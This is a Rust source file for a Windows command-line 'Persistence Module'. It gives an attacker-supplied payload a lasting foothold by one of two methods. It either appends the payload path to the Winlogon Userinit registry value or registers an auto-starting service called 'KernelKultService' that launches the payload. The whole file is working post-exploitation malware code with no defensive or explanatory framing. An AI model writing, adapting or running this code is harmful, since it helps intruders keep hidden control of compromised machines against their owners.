use std::env;
use std::ptr::null;
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Registry::*;
use windows_sys::Win32::System::Services::*;

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 3 {
        println!("Persistence Module");
        println!("Usage: persist <winlogon|service> <payload_path>");
        return;
    }

    let method = &args[1];
    let payload = &args[2];

    match method.as_str() {
        "winlogon" => persist_winlogon(payload),
        "service" => persist_service(payload),
        _ => println!("[!] Unknown method: {}", method),
    }
}

fn persist_winlogon(payload_path: &str) {
    println!("[*] Attempting Winlogon persistence (Userinit)...");

    unsafe {
        let mut h_key: HKEY = 0;
        let subkey = encode_utf16("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon");

        if RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey.as_ptr(), 0, KEY_READ | KEY_WRITE, &mut h_key) != 0 {
            println!("[!] Failed to open Winlogon key. Admin rights required?");
            return;
        }

        let mut size: u32 = 0;
        let value_name = encode_utf16("Userinit");
        RegQueryValueExW(h_key, value_name.as_ptr(), std::ptr::null_mut(), std::ptr::null_mut(), std::ptr::null_mut(), &mut size);

        let mut data = vec![0u16; (size / 2) as usize];
        if RegQueryValueExW(h_key, value_name.as_ptr(), std::ptr::null_mut(), std::ptr::null_mut(), data.as_mut_ptr() as *mut _, &mut size) != 0 {
            println!("[!] Failed to read Userinit value.");
            RegCloseKey(h_key);
            return;
        }

        let current_val = String::from_utf16_lossy(&data).trim_matches(char::from(0)).to_string();
        if current_val.contains(payload_path) {
            println!("[!] Userinit already contains payload path.");
            RegCloseKey(h_key);
            return;
        }

        let new_val = format!("{},{}", current_val, payload_path);
        let new_val_utf16 = encode_utf16(&new_val);

        if RegSetValueExW(h_key, value_name.as_ptr(), 0, REG_SZ, new_val_utf16.as_ptr() as *const _, (new_val_utf16.len() * 2) as u32) == 0 {
            println!("[+] Winlogon persistence established successfully!");
        } else {
            println!("[!] RegSetValueExW failed. Error: {}", GetLastError());
        }

        RegCloseKey(h_key);
    }
}

fn persist_service(payload_path: &str) {
    println!("[*] Attempting Service persistence...");

    unsafe {
        let scm = OpenSCManagerW(null(), null(), SC_MANAGER_CREATE_SERVICE);
        if scm == 0 {
            println!("[!] OpenSCManagerW failed. Admin rights required?");
            return;
        }

        let service_name = encode_utf16("KernelKultService");
        let display_name = encode_utf16("KernelKult Background Service");
        let payload_utf16 = encode_utf16(payload_path);

        let service = CreateServiceW(
            scm,
            service_name.as_ptr(),
            display_name.as_ptr(),
            SERVICE_ALL_ACCESS,
            SERVICE_WIN32_OWN_PROCESS,
            SERVICE_AUTO_START,
            SERVICE_ERROR_NORMAL,
            payload_utf16.as_ptr(),
            null(),
            std::ptr::null_mut(), // lpdwtagid
            null(),
            null(),
            null(),
        );

        if service != 0 {
            println!("[+] Service created successfully!");
            CloseServiceHandle(service);
        } else {
            println!("[!] CreateServiceW failed. Error: {}", GetLastError());
        }

        CloseServiceHandle(scm);
    }
}

fn encode_utf16(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}
